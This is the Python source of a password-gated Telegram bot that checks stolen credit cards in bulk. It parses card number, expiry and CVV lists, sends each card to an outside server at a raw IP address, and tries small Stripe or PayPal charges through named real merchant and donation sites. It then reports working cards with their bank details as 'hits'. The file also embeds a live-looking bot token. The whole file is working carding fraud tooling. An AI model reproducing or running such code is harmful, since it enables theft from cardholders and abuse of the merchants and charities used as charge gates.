import telebot
import requests
import re
import time

# --- إعدادات Mr Lucifr 💀 ---
API_TOKEN = '7969748533:AAEqpBUO15g8dsTL-Li7HXcXHaCLc8X3K0M'
BOT_PASSWORD = "123Lucifr@" 
bot = telebot.TeleBot(API_TOKEN)
user_status = {}
STRIPE_GATE = "https://dominileather.com"
PAYPAL_GATE = "https://www.northidahowaterpolo.org/donations/donation-form/"

# الكلمات المفتاحية للـ Hits الحقيقية
HITS_KEYWORDS = ["success", "charged", "approved", "succeeded", "completed", "authorized", "captured", "live", "active", "cvv_match"]

def get_bin_info(cc):
    """جلب بيانات البنك والدولة (BIN Lookup)"""
    try:
        bin_num = cc[:6]
        res = requests.get(f"https://lookup.binlist.net/{bin_num}", timeout=5).json()
        bank = res.get('bank', {}).get('name', 'N/A')
        country = res.get('country', {}).get('name', 'N/A')
        emoji = res.get('country', {}).get('emoji', '🌍')
        brand = res.get('brand', 'N/A').upper()
        return f"Bank: {bank}\nBrand: {brand}\nCountry: {country} {emoji}"
    except:
        return "Bank: Unknown\nBrand: Unknown\nCountry: Unknown 🌍"

@bot.message_handler(commands=['start'])
def start(m):
    user_status[m.chat.id] = {'auth': False, 'gate': None, 'amount': 1, 'running': False}
    bot.send_message(m.chat.id, "🔒 **Mr Lucifr 💀 Security**\nEnter Password:")

@bot.message_handler(func=lambda m: user_status.get(m.chat.id, {}).get('auth') == False)
def check_pw(m):
    if m.text == BOT_PASSWORD:
        user_status[m.chat.id]['auth'] = True
        kb = telebot.types.InlineKeyboardMarkup()
        kb.add(telebot.types.InlineKeyboardButton("Stripe 💳", callback_data="gate_s"),
               telebot.types.InlineKeyboardButton("PayPal 🅿️", callback_data="gate_p"))
        bot.send_message(m.chat.id, "✅ Verified! Choose Gate:", reply_markup=kb)
    else: bot.reply_to(m, "❌ Wrong Password!")

@bot.callback_query_handler(func=lambda c: c.data.startswith('gate_'))
def set_gate(c):
    user_status[c.message.chat.id]['gate'] = "Stripe" if c.data == "gate_s" else "PayPal"
    kb = telebot.types.InlineKeyboardMarkup()
    kb.row(telebot.types.InlineKeyboardButton("0.1$", callback_data="amt_0.1"), 
           telebot.types.InlineKeyboardButton("1$", callback_data="amt_1"))
    bot.edit_message_text(f"⚙️ Gate: {user_status[c.message.chat.id]['gate']}\nChoose Amount:", c.message.chat.id, c.message.message_id, reply_markup=kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith('amt_'))
def set_amt(c):
    user_status[c.message.chat.id]['amount'] = c.data.split('_')[1]
    bot.edit_message_text(f"✅ Ready! Send list, Mr Lucifr 💀", c.message.chat.id, c.message.message_id)

@bot.message_handler(func=lambda m: True)
def process(m):
    cid = m.chat.id
    if not user_status.get(cid, {}).get('auth'): return
    cards = re.findall(r'\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}', m.text)
    if not cards: return

    user_status[cid]['running'] = True 
    charged, declined, gate, amt = 0, 0, user_status[cid]['gate'], user_status[cid]['amount']
    status_msg = bot.send_message(cid, f"🚀 **Checking {len(cards)} cards...**")

    for i, card in enumerate(cards):
        if not user_status[cid]['running']: break
        start_t = time.time()
        base_url = STRIPE_GATE if gate == "Stripe" else PAYPAL_GATE
        api_url = f"http://151.247.197.54:5000/tome?cc={card}&url={base_url}&price={amt}"
        
        try:
            r = requests.get(api_url, timeout=25).text.lower()
            # فحص الـ Hit الحقيقي وتجنب رسائل الـ Access Denied
            if any(word in r for word in HITS_KEYWORDS) and "access denied" not in r:
                charged += 1
                bin_data = get_bin_info(card)
                time_t = round(time.time() - start_t, 2)
                # التنسيق الاحترافي
                msg = (f"✅ **{gate.upper()} AUTH - LIVE**\n━━━━━━━━━━━━━━\n"
                       f"💳 **Card:** `{card}`\n🏛️ **{bin_data}**\n"
                       f"⏱️ **Time:** {time_t}s\n👤 **By:** Mr Lucifr 💀\n━━━━━━━━━━━━━━")
                bot.send_message(cid, msg, parse_mode="Markdown")
            else: declined += 1
            bot.edit_message_text(f"🚀 **Auto-Check**\n⏳ Progress: `{i+1}/{len(cards)}`\n🟢 Charged: `{charged}`\n🔴 Declined: `{declined}`", cid, status_msg.message_id)
        except: declined += 1
        time.sleep(0.5)

print("ONLINE BOT RUNNING...")
bot.infinity_polling()